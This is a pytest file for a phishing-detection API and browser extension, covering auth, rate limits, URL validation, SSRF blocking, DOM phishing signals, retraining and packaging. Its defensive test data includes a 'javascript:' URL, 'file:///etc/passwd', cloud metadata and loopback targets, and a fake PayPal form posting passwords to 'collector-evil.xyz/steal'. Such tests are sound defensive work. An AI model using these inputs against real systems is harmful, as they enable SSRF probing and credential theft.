"""Day 4 tests: API key auth, rate limiting, input validation, sandboxed fetch, retraining, and packaging."""

import subprocess
import zipfile

from fastapi.testclient import TestClient

from app.api.main import app
from app.api.security import RATE_LIMITER
from app.config import get_settings
from app.db.models import ModelVersion
from app.db.session import SessionLocal
from app.ml.retrain import run_retrain
from app.scripts.package_extension import package_extension
from app.services.sandbox_fetch import analyze_dom_signals, inspect_page_in_sandbox


def test_api_key_authentication_enforced(api_headers):
    with TestClient(app) as client:
        # Missing key -> 401
        r_missing = client.post("/api/v1/check", json={"url": "https://example.com"})
        assert r_missing.status_code == 401

        # Wrong key -> 401
        r_wrong = client.post(
            "/api/v1/check",
            headers={"X-API-Key": "not-the-right-key"},
            json={"url": "https://example.com"},
        )
        assert r_wrong.status_code == 401

        # Valid key -> 200
        r_ok = client.post(
            "/api/v1/check",
            headers=api_headers,
            json={"url": "https://example.com"},
        )
        assert r_ok.status_code == 200


def test_rate_limiting_returns_429(monkeypatch, api_headers):
    settings = get_settings()
    monkeypatch.setattr(settings, "rate_limit_requests", 2)
    monkeypatch.setattr(settings, "rate_limit_window_seconds", 60)
    RATE_LIMITER.reset()

    with TestClient(app) as client:
        for _ in range(2):
            ok = client.get("/api/v1/models", headers=api_headers)
            assert ok.status_code == 200
        blocked = client.get("/api/v1/models", headers=api_headers)
        assert blocked.status_code == 429
        assert "Retry-After" in blocked.headers


def test_input_validation_rejects_bad_urls_and_patterns(api_headers):
    with TestClient(app) as client:
        for bad_url in ["javascript:alert(1)", "file:///etc/passwd", "https://bad url.com/a", "notahost"]:
            resp = client.post("/api/v1/check", headers=api_headers, json={"url": bad_url})
            assert resp.status_code == 422

        bad_list = client.post(
            "/api/v1/lists",
            headers=api_headers,
            json={"list_type": "allow", "match_type": "domain", "pattern": "*.*"},
        )
        assert bad_list.status_code == 422


def test_sandbox_ssrf_guard_timeout_and_dom_analysis(monkeypatch):
    # Private/loopback/metadata targets must be blocked before browser invocation
    for internal_url in [
        "http://127.0.0.1:8000/admin",
        "http://169.254.169.254/latest/meta-data/",
        "http://10.0.0.5/login",
        "http://localhost/secret",
    ]:
        res = inspect_page_in_sandbox(internal_url)
        assert res.status == "blocked_ssrf", f"Expected SSRF block for {internal_url}, got {res}"

    # DOM signal extraction detects brand-impersonating password form
    fake_html = """
    <html><head><title>PayPal Account Verification</title></head>
    <body><form action="https://collector-evil.xyz/steal"><input type="password" name="pw"></form></body></html>
    """
    sig = analyze_dom_signals("https://verify-login-portal.xyz/auth", fake_html)
    assert sig.status == "ok"
    assert sig.has_password_input is True
    assert sig.brand_mismatch_in_title == "paypal"
    assert sig.risk_boost > 0
    assert len(sig.reasons) >= 1

    # Timeout handling when headless browser hangs
    def _raise_timeout(*_args, **_kwargs):
        raise subprocess.TimeoutExpired(cmd="chromium", timeout=1.0)

    monkeypatch.setattr("app.services.sandbox_fetch._run_local_headless_fetch", _raise_timeout)
    monkeypatch.setattr("app.services.sandbox_fetch.validate_public_fetch_target", lambda u: u)
    timed_out = inspect_page_in_sandbox("https://example.com", timeout_seconds=1.0)
    assert timed_out.status == "timeout"


def test_retrain_dry_run_stages_candidate_without_activating():
    result = run_retrain(
        version_tag="v0.2.1-test-candidate",
        refresh_feeds=False,
        dry_run=True,
    )
    assert result["activated"] is False
    assert result["metrics"]["f1"] >= 0.92

    with SessionLocal() as db:
        cand = db.query(ModelVersion).filter(ModelVersion.version_tag == "v0.2.1-test-candidate").first()
        assert cand is not None
        assert cand.is_active is False
        artifact_path = cand.artifact_path
        db.delete(cand)
        db.commit()

    from pathlib import Path
    cand_file = Path(__file__).resolve().parent.parent / artifact_path
    if cand_file.exists():
        cand_file.unlink()
    retrain_csv = Path(__file__).resolve().parent.parent / "data" / "processed" / "retrain_dataset.csv"
    if retrain_csv.exists():
        retrain_csv.unlink()


def test_package_extension_creates_valid_zip():
    zip_path = package_extension()
    assert zip_path.exists()
    with zipfile.ZipFile(zip_path, "r") as zf:
        names = set(zf.namelist())
        assert "manifest.json" in names
        assert "background.js" in names
        assert "warning.html" in names
